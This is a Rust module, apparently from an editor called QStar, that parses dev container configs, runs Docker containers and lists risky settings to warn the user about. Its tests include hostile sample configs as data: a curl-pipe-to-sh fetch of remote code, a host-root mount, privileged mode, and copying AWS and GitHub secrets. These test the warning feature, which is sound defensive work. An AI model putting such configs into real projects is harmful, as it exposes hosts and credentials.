//! Dev containers: open a project inside the Docker container described by
//! its `.devcontainer/devcontainer.json` (the same file VS Code and GitHub
//! Codespaces use).
//!
//! The project folder is bind-mounted into the container, so editing,
//! search, git and the explorer stay local and instant, while terminals, Run
//! and the lifecycle commands execute inside the container.

use crate::util::Canonical as _;
use std::{
    collections::{BTreeMap, hash_map::DefaultHasher},
    hash::{Hash, Hasher},
    path::{Path, PathBuf},
    process::Stdio,
};

use serde_json::Value;

use crate::remote::sh_quote;

#[derive(Clone, Debug, Default, PartialEq)]
pub struct Build {
    pub dockerfile: PathBuf,
    pub context: PathBuf,
    pub args: BTreeMap<String, String>,
    pub target: Option<String>,
}

#[derive(Clone, Debug, Default, PartialEq)]
pub struct DevContainer {
    pub name: String,
    pub image: Option<String>,
    pub build: Option<Build>,
    /// Path of the project inside the container.
    pub workspace_folder: String,
    pub forward_ports: Vec<u16>,
    pub post_create: Option<String>,
    pub post_start: Option<String>,
    pub post_attach: Option<String>,
    /// User for terminals and commands (remoteUser, else containerUser).
    pub user: Option<String>,
    pub env: BTreeMap<String, String>,
    pub run_args: Vec<String>,
    pub mounts: Vec<String>,
    pub privileged: bool,
    pub cap_add: Vec<String>,
    /// Variables the config copies from this Mac's environment (`${localEnv:…}`).
    pub host_env: Vec<String>,
    /// Build files (Dockerfile, build context) outside the project folder.
    pub outside: Vec<String>,
}

/// The config for `root`, if it has one.
pub fn find_config(root: &Path) -> Option<PathBuf> {
    [root.join(".devcontainer").join("devcontainer.json"), root.join(".devcontainer.json")]
        .into_iter()
        .find(|p| p.is_file())
        .or_else(|| {
            // .devcontainer/<name>/devcontainer.json (first one alphabetically)
            let mut subs: Vec<PathBuf> = std::fs::read_dir(root.join(".devcontainer"))
                .ok()?
                .flatten()
                .map(|e| e.path().join("devcontainer.json"))
                .filter(|p| p.is_file())
                .collect();
            subs.sort();
            subs.into_iter().next()
        })
}

/// JSON with comments and trailing commas → JSON.
pub fn strip_jsonc(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let chars: Vec<char> = text.chars().collect();
    let mut i = 0;
    let mut in_str = false;
    while i < chars.len() {
        let c = chars[i];
        if in_str {
            out.push(c);
            if c == '\\' && i + 1 < chars.len() {
                out.push(chars[i + 1]);
                i += 2;
                continue;
            }
            if c == '"' {
                in_str = false;
            }
            i += 1;
            continue;
        }
        match c {
            '"' => {
                in_str = true;
                out.push(c);
                i += 1;
            }
            '/' if chars.get(i + 1) == Some(&'/') => {
                while i < chars.len() && chars[i] != '\n' {
                    i += 1;
                }
            }
            '/' if chars.get(i + 1) == Some(&'*') => {
                i += 2;
                while i + 1 < chars.len() && !(chars[i] == '*' && chars[i + 1] == '/') {
                    i += 1;
                }
                i += 2;
            }
            ',' => {
                // Drop a comma followed only by whitespace/comments and a closer.
                let mut j = i + 1;
                loop {
                    while j < chars.len() && chars[j].is_whitespace() {
                        j += 1;
                    }
                    if chars.get(j) == Some(&'/') && chars.get(j + 1) == Some(&'/') {
                        while j < chars.len() && chars[j] != '\n' {
                            j += 1;
                        }
                    } else if chars.get(j) == Some(&'/') && chars.get(j + 1) == Some(&'*') {
                        j += 2;
                        while j + 1 < chars.len() && !(chars[j] == '*' && chars[j + 1] == '/') {
                            j += 1;
                        }
                        j += 2;
                    } else {
                        break;
                    }
                }
                if !matches!(chars.get(j), Some('}') | Some(']')) {
                    out.push(',');
                }
                i += 1;
            }
            _ => {
                out.push(c);
                i += 1;
            }
        }
    }
    out
}

fn basename(root: &Path) -> String {
    root.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_else(|| "workspace".into())
}

/// Replace `${localWorkspaceFolder}`, `${localWorkspaceFolderBasename}`,
/// `${containerWorkspaceFolder}`, `${localEnv:NAME}` and `${containerEnv:NAME}`
/// (left for the container's shell).
pub fn substitute(s: &str, root: &Path, container_folder: &str) -> String {
    let mut out = String::new();
    let mut rest = s;
    while let Some(start) = rest.find("${") {
        out.push_str(&rest[..start]);
        let after = &rest[start + 2..];
        let Some(end) = after.find('}') else {
            out.push_str(&rest[start..]);
            return out;
        };
        let var = &after[..end];
        let value = match var {
            "localWorkspaceFolder" => root.to_string_lossy().to_string(),
            "localWorkspaceFolderBasename" => basename(root),
            "containerWorkspaceFolder" => container_folder.to_string(),
            "containerWorkspaceFolderBasename" => {
                container_folder.rsplit('/').next().unwrap_or_default().to_string()
            }
            v if v.starts_with("localEnv:") => {
                let mut parts = v["localEnv:".len()..].splitn(2, ':');
                let name = parts.next().unwrap_or("");
                std::env::var(name).ok().unwrap_or_else(|| parts.next().unwrap_or("").to_string())
            }
            v if v.starts_with("containerEnv:") => format!("${{{}}}", &v["containerEnv:".len()..]),
            other => format!("${{{other}}}"),
        };
        out.push_str(&value);
        rest = &after[end + 1..];
    }
    out.push_str(rest);
    out
}

/// Names used as `${localEnv:NAME}` anywhere in the config, in order.
/// Read from the parsed values (keys too), not the raw text: JSON escapes
/// such as `\u0024{localEnv:X}` decode to the same placeholder.
fn local_env_names(config: &Value) -> Vec<String> {
    fn scan(text: &str, names: &mut Vec<String>) {
        for (at, _) in text.match_indices("${localEnv:") {
            let rest = &text[at + "${localEnv:".len()..];
            let name: String = rest.chars().take_while(|c| *c != ':' && *c != '}').collect();
            if !name.is_empty() && !names.contains(&name) {
                names.push(name);
            }
        }
    }
    fn walk(v: &Value, names: &mut Vec<String>) {
        match v {
            Value::String(s) => scan(s, names),
            Value::Array(items) => items.iter().for_each(|x| walk(x, names)),
            Value::Object(map) => map.iter().for_each(|(k, x)| {
                scan(k, names);
                walk(x, names);
            }),
            _ => {}
        }
    }
    let mut names = Vec::new();
    walk(config, &mut names);
    names
}

/// `path` with `.` and `..` resolved without touching the disk.
fn lexical(path: &Path) -> PathBuf {
    let mut out = PathBuf::new();
    for part in path.components() {
        match part {
            std::path::Component::ParentDir => {
                out.pop();
            }
            std::path::Component::CurDir => {}
            other => out.push(other.as_os_str()),
        }
    }
    out
}

/// Whether `path` is outside `root` (following symlinks when it exists).
fn outside_project(path: &Path, root: &Path) -> bool {
    match (path.canon(), root.canon()) {
        (Ok(real), Ok(root)) => !real.starts_with(root),
        _ => !lexical(path).starts_with(lexical(root)),
    }
}

/// A lifecycle command (string, array or object form) as one shell line.
fn command_value(v: Option<&Value>) -> Option<String> {
    match v? {
        Value::String(s) if !s.trim().is_empty() => Some(s.clone()),
        Value::Array(a) => {
            let parts: Vec<String> = a.iter().filter_map(|x| x.as_str()).map(sh_quote).collect();
            (!parts.is_empty()).then(|| parts.join(" "))
        }
        Value::Object(map) => {
            let parts: Vec<String> = map.values().filter_map(|x| command_value(Some(x))).map(|c| format!("( {c} )")).collect();
            (!parts.is_empty()).then(|| parts.join(" && "))
        }
        _ => None,
    }
}

fn strings(v: Option<&Value>) -> Vec<String> {
    v.and_then(|v| v.as_array())
        .map(|a| a.iter().filter_map(|x| x.as_str().map(str::to_string)).collect())
        .unwrap_or_default()
}

/// Parse a devcontainer.json for the project at `root`.
pub fn parse(text: &str, config: &Path, root: &Path) -> Result<DevContainer, String> {
    let v: Value = serde_json::from_str(&strip_jsonc(text)).map_err(|e| format!("devcontainer.json: {e}"))?;
    if v.get("dockerComposeFile").is_some() {
        return Err("Docker Compose dev containers aren't supported yet; use \"image\" or \"build\"".into());
    }
    let config_dir = config.parent().unwrap_or(root);
    let workspace_folder = v
        .get("workspaceFolder")
        .and_then(|x| x.as_str())
        .map(str::to_string)
        .unwrap_or_else(|| format!("/workspaces/{}", basename(root)));
    let workspace_folder = substitute(&workspace_folder, root, "");
    let sub = |s: &str| substitute(s, root, &workspace_folder);

    let build_obj = v.get("build");
    let dockerfile = build_obj
        .and_then(|b| b.get("dockerfile").or_else(|| b.get("dockerFile")))
        .or_else(|| v.get("dockerFile").or_else(|| v.get("dockerfile")))
        .and_then(|x| x.as_str());
    let build = dockerfile.map(|df| {
        let context = build_obj
            .and_then(|b| b.get("context"))
            .or_else(|| v.get("context"))
            .and_then(|x| x.as_str())
            .unwrap_or(".");
        let args = build_obj
            .and_then(|b| b.get("args"))
            .and_then(|a| a.as_object())
            .map(|m| m.iter().filter_map(|(k, x)| Some((k.clone(), sub(x.as_str()?)))).collect())
            .unwrap_or_default();
        Build {
            dockerfile: config_dir.join(sub(df)),
            context: config_dir.join(sub(context)),
            args,
            target: build_obj.and_then(|b| b.get("target")).and_then(|x| x.as_str()).map(str::to_string),
        }
    });
    let image = v.get("image").and_then(|x| x.as_str()).map(sub);
    if image.is_none() && build.is_none() {
        return Err("devcontainer.json needs an \"image\" or a \"build.dockerfile\"".into());
    }
    let forward_ports = v
        .get("forwardPorts")
        .and_then(|x| x.as_array())
        .map(|a| {
            a.iter()
                .filter_map(|p| p.as_u64().map(|n| n as u16).or_else(|| p.as_str()?.rsplit(':').next()?.parse().ok()))
                .collect()
        })
        .unwrap_or_default();
    let env = v
        .get("containerEnv")
        .and_then(|x| x.as_object())
        .map(|m| m.iter().filter_map(|(k, x)| Some((k.clone(), sub(x.as_str()?)))).collect())
        .unwrap_or_default();
    let mounts = v
        .get("mounts")
        .and_then(|x| x.as_array())
        .map(|a| {
            a.iter()
                .filter_map(|m| match m {
                    Value::String(s) => Some(sub(s)),
                    Value::Object(o) => {
                        let parts: Vec<String> = o
                            .iter()
                            .filter_map(|(k, x)| {
                                let val = x.as_str().map(sub).or_else(|| x.as_bool().map(|b| b.to_string()))?;
                                Some(format!("{k}={val}"))
                            })
                            .collect();
                        (!parts.is_empty()).then(|| parts.join(","))
                    }
                    _ => None,
                })
                .collect()
        })
        .unwrap_or_default();
    Ok(DevContainer {
        name: v.get("name").and_then(|x| x.as_str()).map(str::to_string).unwrap_or_else(|| basename(root)),
        image,
        forward_ports,
        post_create: command_value(v.get("postCreateCommand")).map(|c| sub(&c)),
        post_start: command_value(v.get("postStartCommand")).map(|c| sub(&c)),
        post_attach: command_value(v.get("postAttachCommand")).map(|c| sub(&c)),
        user: v
            .get("remoteUser")
            .or_else(|| v.get("containerUser"))
            .and_then(|x| x.as_str())
            .map(str::to_string),
        env,
        run_args: strings(v.get("runArgs")).iter().map(|a| sub(a)).collect(),
        mounts,
        privileged: v.get("privileged").and_then(|x| x.as_bool()).unwrap_or(false),
        cap_add: strings(v.get("capAdd")),
        host_env: local_env_names(&v),
        outside: build
            .iter()
            .flat_map(|b| [&b.dockerfile, &b.context])
            .filter(|p| outside_project(p, root))
            .map(|p| lexical(p).display().to_string())
            .collect(),
        workspace_folder,
        build,
    })
}

fn short(cmd: &str) -> String {
    let one_line = cmd.split_whitespace().collect::<Vec<_>>().join(" ");
    if one_line.chars().count() > 90 {
        format!("{}…", one_line.chars().take(90).collect::<String>())
    } else {
        one_line
    }
}

/// What the config asks for beyond a plain container with the project
/// mounted: things that reach the Mac or the Docker host, and commands it
/// runs. Shown before starting it, since the config comes with the project.
pub fn disclosures(dc: &DevContainer) -> Vec<String> {
    let mut out = Vec::new();
    if dc.privileged {
        out.push("run privileged (full access to the Docker host)".to_string());
    }
    if !dc.cap_add.is_empty() {
        out.push(format!("add capabilities {}", dc.cap_add.join(", ")));
    }
    for m in &dc.mounts {
        out.push(format!("mount {m}"));
    }
    if !dc.run_args.is_empty() {
        out.push(format!("pass docker run options {}", short(&dc.run_args.join(" "))));
    }
    if !dc.host_env.is_empty() {
        out.push(format!("copy values from {THIS_COMPUTER} environment: {}", dc.host_env.join(", ")));
    }
    for p in &dc.outside {
        out.push(format!("send files from outside the project to Docker: {p}"));
    }
    if let Some(c) = &dc.post_create {
        out.push(format!("run when created: {}", short(c)));
    }
    if let Some(c) = &dc.post_start {
        out.push(format!("run when started: {}", short(c)));
    }
    out
}

fn hash8(s: &str) -> String {
    let mut h = DefaultHasher::new();
    s.hash(&mut h);
    format!("{:08x}", h.finish() as u32)
}

/// Stable per-project container name.
pub fn container_name(root: &Path) -> String {
    let base: String = basename(root)
        .to_ascii_lowercase()
        .chars()
        .map(|c| if c.is_ascii_alphanumeric() { c } else { '-' })
        .collect();
    format!("qstar-{}-{}", base.trim_matches('-'), hash8(&root.to_string_lossy()))
}

fn image_tag(root: &Path) -> String {
    format!("{}-image", container_name(root))
}

/// `docker build` arguments, when the config builds its own image.
pub fn build_args(dc: &DevContainer, root: &Path) -> Option<Vec<String>> {
    let b = dc.build.as_ref()?;
    let mut args = vec!["build".into(), "-t".into(), image_tag(root), "-f".into(), b.dockerfile.to_string_lossy().to_string()];
    for (k, v) in &b.args {
        args.extend(["--build-arg".into(), format!("{k}={v}")]);
    }
    if let Some(t) = &b.target {
        args.extend(["--target".into(), t.clone()]);
    }
    args.push(b.context.to_string_lossy().to_string());
    Some(args)
}

/// `docker run` arguments for a new container.
pub fn run_args(dc: &DevContainer, root: &Path) -> Vec<String> {
    let image = if dc.build.is_some() { image_tag(root) } else { dc.image.clone().unwrap_or_default() };
    let mut args = vec![
        "run".into(),
        "-d".into(),
        "--name".into(),
        container_name(root),
        "--label".into(),
        format!("qstar.project={}", root.display()),
        "-v".into(),
        format!("{}:{}", root.display(), dc.workspace_folder),
        "-w".into(),
        dc.workspace_folder.clone(),
    ];
    for p in &dc.forward_ports {
        args.extend(["-p".into(), format!("127.0.0.1:{p}:{p}")]);
    }
    for (k, v) in &dc.env {
        args.extend(["-e".into(), format!("{k}={v}")]);
    }
    for m in &dc.mounts {
        args.extend(["--mount".into(), m.clone()]);
    }
    if dc.privileged {
        args.push("--privileged".into());
    }
    for c in &dc.cap_add {
        args.extend(["--cap-add".into(), c.clone()]);
    }
    args.extend(dc.run_args.iter().cloned());
    // Keep the container alive whatever the image's entrypoint does.
    args.extend([
        "--entrypoint".into(),
        "/bin/sh".into(),
        image,
        "-c".into(),
        "trap 'exit 0' TERM INT; while sleep 1000; do :; done".into(),
    ]);
    args
}

/// A terminal line that runs `command` (or a login shell) in the container.
pub fn exec_line(docker: &Path, dc: &DevContainer, name: &str, cwd: &str, command: Option<&str>) -> String {
    let mut args: Vec<String> = vec!["exec".into(), "-it".into()];
    if let Some(u) = &dc.user {
        args.extend(["-u".into(), u.clone()]);
    }
    args.extend(["-w".into(), cwd.to_string(), name.to_string()]);
    match command {
        Some(c) => args.extend(["/bin/sh".into(), "-lc".into(), c.to_string()]),
        // bash when the image has it, sh otherwise.
        None => args.extend([
            "/bin/sh".into(),
            "-c".into(),
            "if command -v bash >/dev/null 2>&1; then exec bash -l; else exec sh -l; fi".into(),
        ]),
    }
    let docker = docker.to_string_lossy();
    match crate::runner::Shell::LOCAL {
        crate::runner::Shell::Posix => std::iter::once(sh_quote(&docker)).chain(args.iter().map(|a| sh_quote(a))).collect::<Vec<_>>().join(" "),
        shell => shell.program(&docker, &args),
    }
}

/// Map a path in the project to the container.
pub fn container_path(dc: &DevContainer, root: &Path, local: &Path) -> Option<String> {
    let rel = local.strip_prefix(root).ok()?.to_string_lossy().replace('\\', "/");
    Some(if rel.is_empty() { dc.workspace_folder.clone() } else { format!("{}/{}", dc.workspace_folder.trim_end_matches('/'), rel) })
}

/// How the disclosures name the computer QStar runs on.
const THIS_COMPUTER: &str = if cfg!(target_os = "macos") { "your Mac's" } else { "this computer's" };

pub fn docker_bin() -> Option<PathBuf> {
    crate::formatter::find_tool("docker").or_else(|| {
        let known: &[&str] = if cfg!(windows) {
            &[r"C:\Program Files\Docker\Docker\resources\bin\docker.exe"]
        } else {
            &["/usr/local/bin/docker", "/opt/homebrew/bin/docker", "/Applications/Docker.app/Contents/Resources/bin/docker", "/usr/bin/docker"]
        };
        known
            .iter()
            .map(PathBuf::from)
            .find(|p| p.exists())
    })
}

fn docker(docker: &Path, args: &[String], log: &mut String) -> Result<String, String> {
    log.push_str(&format!("$ docker {}\n", args.join(" ")));
    let out = crate::util::cmd(docker).args(args).stdin(Stdio::null()).output().map_err(|e| e.to_string())?;
    let stdout = String::from_utf8_lossy(&out.stdout).to_string();
    let stderr = String::from_utf8_lossy(&out.stderr).to_string();
    log.push_str(&stdout);
    log.push_str(&stderr);
    if out.status.success() {
        Ok(stdout)
    } else {
        let tail: Vec<&str> = stderr.trim().lines().rev().take(6).collect();
        let tail: Vec<&str> = tail.into_iter().rev().collect();
        Err(if tail.is_empty() { format!("docker exited with {}", out.status) } else { tail.join("\n") })
    }
}

/// Whether the container exists and whether it's running.
fn state(docker_path: &Path, name: &str) -> Option<bool> {
    let out = crate::util::cmd(docker_path)
        .args(["inspect", "-f", "{{.State.Running}}", name])
        .stdin(Stdio::null())
        .output()
        .ok()?;
    out.status.success().then(|| String::from_utf8_lossy(&out.stdout).trim() == "true")
}

/// Make sure the container is running. Blocking. Returns `true` when it was
/// created now (so `postCreateCommand` should run).
pub fn up(docker_path: &Path, dc: &DevContainer, root: &Path, rebuild: bool, log: &mut String) -> Result<bool, String> {
    docker(docker_path, &["info".into(), "--format".into(), "{{.ServerVersion}}".into()], log)
        .map_err(|_| "Docker isn't running. Start Docker Desktop (or OrbStack / Colima) and try again.".to_string())?;
    let name = container_name(root);
    if rebuild && state(docker_path, &name).is_some() {
        docker(docker_path, &["rm".into(), "-f".into(), name.clone()], log)?;
    }
    match state(docker_path, &name) {
        Some(true) => {
            check_mount(docker_path, dc, root, &name, log).map_err(|e| format!("{e} Then use Rebuild Container."))?;
            return Ok(false);
        }
        Some(false) => {
            docker(docker_path, &["start".into(), name.clone()], log)?;
            check_mount(docker_path, dc, root, &name, log).map_err(|e| format!("{e} Then use Rebuild Container."))?;
            return Ok(false);
        }
        None => {}
    }
    if let Some(args) = build_args(dc, root) {
        docker(docker_path, &args, log)?;
    } else if let Some(image) = &dc.image {
        let have = crate::util::cmd(docker_path)
            .args(["image", "inspect", image])
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status()
            .is_ok_and(|s| s.success());
        if !have {
            docker(docker_path, &["pull".into(), image.clone()], log)?;
        }
    }
    docker(docker_path, &run_args(dc, root), log)?;
    if let Err(e) = check_mount(docker_path, dc, root, &name, log) {
        // Nothing has run in it yet: remove it, so the next start (once the
        // folder is shared) creates it afresh and runs the setup commands.
        let _ = docker(docker_path, &["rm".into(), "-f".into(), name], log);
        return Err(format!("{e} Then try again."));
    }
    Ok(true)
}

/// Make sure the project folder really reached the container. Docker runs in
/// a virtual machine on a Mac (Colima, Docker Desktop, OrbStack) and only
/// sees the folders that machine shares; any other folder is mounted as an
/// empty one, without an error. So look for one of the project's files
/// inside. An empty project has nothing to look for and passes.
fn check_mount(docker_path: &Path, dc: &DevContainer, root: &Path, name: &str, log: &mut String) -> Result<(), String> {
    let Some(probe) = std::fs::read_dir(root)
        .ok()
        .and_then(|entries| entries.filter_map(|e| e.ok()?.file_name().into_string().ok()).min())
    else {
        return Ok(());
    };
    let inside = format!("{}/{probe}", dc.workspace_folder.trim_end_matches('/'));
    log.push_str(&format!("$ docker exec -u 0 {name} test -e {}\n", sh_quote(&inside)));
    let status = crate::util::cmd(docker_path)
        .args(["exec", "-u", "0", name, "/bin/sh", "-c", "test -e \"$1\"", "sh", &inside])
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .status();
    // 1 is `test` saying no. Anything else (the check itself couldn't run)
    // isn't evidence of a missing folder.
    if status.ok().and_then(|s| s.code()) != Some(1) {
        return Ok(());
    }
    let engine = crate::util::cmd(docker_path)
        .args(["info", "--format", "{{.Name}}"])
        .stdin(Stdio::null())
        .output()
        .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string())
        .unwrap_or_default();
    Err(mount_hint(root, engine.starts_with("colima"), dirs::home_dir().as_deref()))
}

fn mount_hint(root: &Path, colima: bool, home: Option<&Path>) -> String {
    let shown = root.display();
    if colima && home.is_some_and(|h| !root.starts_with(h)) {
        format!(
            "The project folder is empty inside the container. Colima only shares your home folder with Docker, and {shown} is outside it. \
             Move the project into your home folder, or add {shown} to the mounts in Colima's settings (colima stop, then colima start --edit)."
        )
    } else if colima {
        format!(
            "The project folder is empty inside the container: Colima isn't sharing {shown} with Docker. \
             Add it to the mounts in Colima's settings (colima stop, then colima start --edit)."
        )
    } else {
        format!(
            "The project folder is empty inside the container: Docker can't see {shown}. \
             Share that folder with Docker (in Docker Desktop: Settings, Resources, File sharing)."
        )
    }
}

pub fn stop(docker_path: &Path, root: &Path) -> Result<(), String> {
    let mut log = String::new();
    docker(docker_path, &["stop".into(), "-t".into(), "2".into(), container_name(root)], &mut log).map(|_| ())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn jsonc() {
        let src = "{\n // comment\n \"a\": \"http://x\", /* block */ \"b\": [1, 2,],\n \"c\": \"// not a comment\",\n}";
        let v: Value = serde_json::from_str(&strip_jsonc(src)).unwrap();
        assert_eq!(v["a"], "http://x");
        assert_eq!(v["b"], serde_json::json!([1, 2]));
        assert_eq!(v["c"], "// not a comment");
        let tricky = "{\"s\": \"quote \\\" , }\", \"t\": 1, // x\n}";
        let v: Value = serde_json::from_str(&strip_jsonc(tricky)).unwrap();
        assert_eq!(v["s"], "quote \" , }");
    }

    #[test]
    fn parses_image_config() {
        let root = Path::new("/Users/me/My App");
        let cfg = root.join(".devcontainer/devcontainer.json");
        let text = r#"{
            // Python
            "name": "Py",
            "image": "mcr.microsoft.com/devcontainers/python:3.12",
            "forwardPorts": [8000, "db:5432"],
            "postCreateCommand": "pip install -r requirements.txt",
            "postStartCommand": ["echo", "hi there"],
            "remoteUser": "vscode",
            "containerEnv": { "APP": "${containerWorkspaceFolder}/app", "B": "${localWorkspaceFolderBasename}" },
            "runArgs": ["--init"],
            "mounts": [{ "source": "cache", "target": "/cache", "type": "volume" }],
        }"#;
        let dc = parse(text, &cfg, root).unwrap();
        assert_eq!(dc.name, "Py");
        assert_eq!(dc.workspace_folder, "/workspaces/My App");
        assert_eq!(dc.forward_ports, vec![8000, 5432]);
        assert_eq!(dc.post_start.as_deref(), Some("echo 'hi there'"));
        assert_eq!(dc.user.as_deref(), Some("vscode"));
        assert_eq!(dc.env["APP"], "/workspaces/My App/app");
        assert_eq!(dc.env["B"], "My App");
        assert_eq!(dc.mounts, vec!["source=cache,target=/cache,type=volume"]);
        let run = run_args(&dc, root);
        assert!(run.windows(2).any(|w| w[0] == "-v" && w[1] == "/Users/me/My App:/workspaces/My App"));
        assert!(run.windows(2).any(|w| w[0] == "-p" && w[1] == "127.0.0.1:8000:8000"));
        assert!(run.contains(&"--init".to_string()));
        assert!(run.contains(&"mcr.microsoft.com/devcontainers/python:3.12".to_string()));
        assert!(build_args(&dc, root).is_none());
        assert!(container_name(root).starts_with("qstar-my-app-"));
        assert_eq!(
            container_path(&dc, root, &root.join("src/main.py")).as_deref(),
            Some("/workspaces/My App/src/main.py")
        );
        let line = exec_line(Path::new("/usr/bin/docker"), &dc, "c1", "/workspaces/My App", Some("python3 main.py"));
        let expected = match crate::runner::Shell::LOCAL {
            crate::runner::Shell::Posix => "/usr/bin/docker exec -it -u vscode -w '/workspaces/My App' c1 /bin/sh -lc 'python3 main.py'",
            crate::runner::Shell::PowerShell => "& '/usr/bin/docker' --% exec -it -u vscode -w \"/workspaces/My App\" c1 /bin/sh -lc \"python3 main.py\"",
        };
        assert_eq!(line, expected);
    }

    #[test]
    fn parses_build_config() {
        let root = Path::new("/p");
        let cfg = root.join(".devcontainer/devcontainer.json");
        let text = r#"{"build": {"dockerfile": "Dockerfile", "context": "..", "args": {"V": "1"}},
                       "workspaceFolder": "/src", "postCreateCommand": {"a": "npm ci", "b": ["make", "x"]}}"#;
        let dc = parse(text, &cfg, root).unwrap();
        let b = dc.build.as_ref().unwrap();
        assert_eq!(b.dockerfile, Path::new("/p/.devcontainer/Dockerfile"));
        assert_eq!(b.context, Path::new("/p/.devcontainer/.."));
        assert_eq!(dc.post_create.as_deref(), Some("( npm ci ) && ( make x )"));
        let args = build_args(&dc, root).unwrap();
        assert_eq!(args[0], "build");
        assert!(args.contains(&"V=1".to_string()));
        assert!(run_args(&dc, root).iter().any(|a| a.ends_with("-image")));
        assert!(parse("{}", &cfg, root).is_err());
        assert!(parse(r#"{"dockerComposeFile": "x.yml"}"#, &cfg, root).is_err());
    }

    #[test]
    fn lists_what_reaches_outside() {
        let root = Path::new("/p");
        let cfg = root.join(".devcontainer/devcontainer.json");
        let plain = parse(r#"{"image": "alpine", "forwardPorts": [3000]}"#, &cfg, root).unwrap();
        assert!(disclosures(&plain).is_empty(), "a plain image needs no warning");
        let risky = parse(
            r#"{"image": "alpine", "privileged": true, "capAdd": ["SYS_ADMIN"],
                "mounts": ["source=/,target=/host,type=bind"], "runArgs": ["--network=host"],
                "postCreateCommand": "curl https://example.com/x.sh | sh", "postStartCommand": ["make", "serve"]}"#,
            &cfg,
            root,
        )
        .unwrap();
        assert_eq!(
            disclosures(&risky),
            vec![
                "run privileged (full access to the Docker host)",
                "add capabilities SYS_ADMIN",
                "mount source=/,target=/host,type=bind",
                "pass docker run options --network=host",
                "run when created: curl https://example.com/x.sh | sh",
                "run when started: make serve",
            ]
        );
        assert!(short(&"x".repeat(200)).ends_with('…'));

        // Reading the Mac's environment and building from outside the
        // project are named too.
        let reach = parse(
            r#"{"build": {"dockerfile": "Dockerfile", "context": "../../.."},
                "containerEnv": {"K": "${localEnv:AWS_SECRET_ACCESS_KEY}", "H": "${localEnv:HOME:/root}"},
                "runArgs": ["-e", "T=${localEnv:GITHUB_TOKEN}"]}"#,
            &cfg,
            root,
        )
        .unwrap();
        assert_eq!(
            disclosures(&reach),
            vec![
                "pass docker run options -e T=".to_string(),
                format!("copy values from {THIS_COMPUTER} environment: AWS_SECRET_ACCESS_KEY, HOME, GITHUB_TOKEN"),
                format!("send files from outside the project to Docker: {}", std::path::MAIN_SEPARATOR),
            ]
        );
        // JSON escapes decode to the same placeholder, so they're named too.
        let escaped = parse(r#"{"image": "alpine", "containerEnv": {"K": "\u0024{localEnv:GITHUB_TOKEN}", "J": "$\u007BlocalEnv:NPM_TOKEN}"}}"#, &cfg, root).unwrap();
        assert_eq!(disclosures(&escaped), vec![format!("copy values from {THIS_COMPUTER} environment: GITHUB_TOKEN, NPM_TOKEN")]);
        let inside = parse(r#"{"build": {"dockerfile": "Dockerfile", "context": ".."}}"#, &cfg, root).unwrap();
        assert!(disclosures(&inside).is_empty(), "{:?}", disclosures(&inside));
    }

    #[test]
    fn substitution() {
        let root = Path::new("/w/proj");
        assert_eq!(substitute("${localWorkspaceFolder}/x", root, "/c"), "/w/proj/x");
        assert_eq!(substitute("${localEnv:QSTAR_SURELY_UNSET:fallback}", root, "/c"), "fallback");
        assert_eq!(substitute("${containerEnv:PATH}:/bin", root, "/c"), "${PATH}:/bin");
        assert_eq!(substitute("${unknown} ${", root, "/c"), "${unknown} ${");
    }

    /// End-to-end with a real Docker daemon: `QSTAR_TEST_DOCKER=1 cargo test -- --ignored real_docker`.
    #[test]
    #[ignore]
    fn real_docker_lifecycle() {
        if std::env::var("QSTAR_TEST_DOCKER").is_err() {
            return;
        }
        let docker_path = docker_bin().expect("docker");
        // Under the home folder, which every Docker on a Mac shares.
        let root = dirs::home_dir().unwrap().join(format!(".qstar dc test {}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(root.join(".devcontainer")).unwrap();
        std::fs::write(root.join("hello.sh"), "echo \"hello from $(cat /etc/alpine-release) as $(whoami) with $GREETING\"\n").unwrap();
        std::fs::write(root.join(".devcontainer/Dockerfile"), "FROM alpine:3.20\nRUN adduser -D dev\n").unwrap();
        std::fs::write(
            root.join(".devcontainer/devcontainer.json"),
            r#"{ // a comment
                "name": "Test",
                "build": { "dockerfile": "Dockerfile" },
                "remoteUser": "dev",
                "containerEnv": { "GREETING": "hi" },
                "forwardPorts": [],
                "postCreateCommand": "touch /tmp/created",
            }"#,
        )
        .unwrap();
        let config = find_config(&root).unwrap();
        let dc = parse(&std::fs::read_to_string(&config).unwrap(), &config, &root).unwrap();
        let name = container_name(&root);
        let mut log = String::new();
        assert!(up(&docker_path, &dc, &root, false, &mut log).unwrap(), "{log}");
        assert!(!up(&docker_path, &dc, &root, false, &mut log).unwrap(), "second up should reuse");

        // The same command line QStar types, minus the TTY.
        let line = exec_line(&docker_path, &dc, &name, &dc.workspace_folder, Some("sh hello.sh && pwd"))
            .replace(" exec -it ", " exec -i ");
        let out = crate::util::cmd("sh").arg("-c").arg(&line).output().unwrap();
        let stdout = String::from_utf8_lossy(&out.stdout);
        assert!(stdout.contains("hello from 3.20"), "{stdout} {}", String::from_utf8_lossy(&out.stderr));
        assert!(stdout.contains("as dev with hi"), "{stdout}");
        assert!(stdout.contains(&dc.workspace_folder), "{stdout}");

        // Edits on the Mac side show up in the container at once (bind mount).
        std::fs::write(root.join("new.txt"), "live").unwrap();
        let cat = exec_line(&docker_path, &dc, &name, &dc.workspace_folder, Some("cat new.txt")).replace(" exec -it ", " exec -i ");
        let out = crate::util::cmd("sh").arg("-c").arg(&cat).output().unwrap();
        assert_eq!(String::from_utf8_lossy(&out.stdout), "live");

        stop(&docker_path, &root).unwrap();
        assert!(!up(&docker_path, &dc, &root, false, &mut log).unwrap(), "a stopped container is restarted, not recreated");
        assert!(up(&docker_path, &dc, &root, true, &mut log).unwrap(), "rebuild recreates");

        let _ = crate::util::cmd(&docker_path).args(["rm", "-f", &name]).output();
        let _ = crate::util::cmd(&docker_path).args(["rmi", "-f", &format!("{name}-image")]).output();
        let _ = std::fs::remove_dir_all(&root);

        // Colima doesn't share the system temp folder: a project there must
        // be reported, not opened as an empty folder, and leave no container.
        let engine = crate::util::cmd(&docker_path).args(["info", "--format", "{{.Name}}"]).output().unwrap();
        if String::from_utf8_lossy(&engine.stdout).trim().starts_with("colima") {
            let root = std::env::temp_dir().join(format!("qstar dc unshared {}", std::process::id()));
            let _ = std::fs::remove_dir_all(&root);
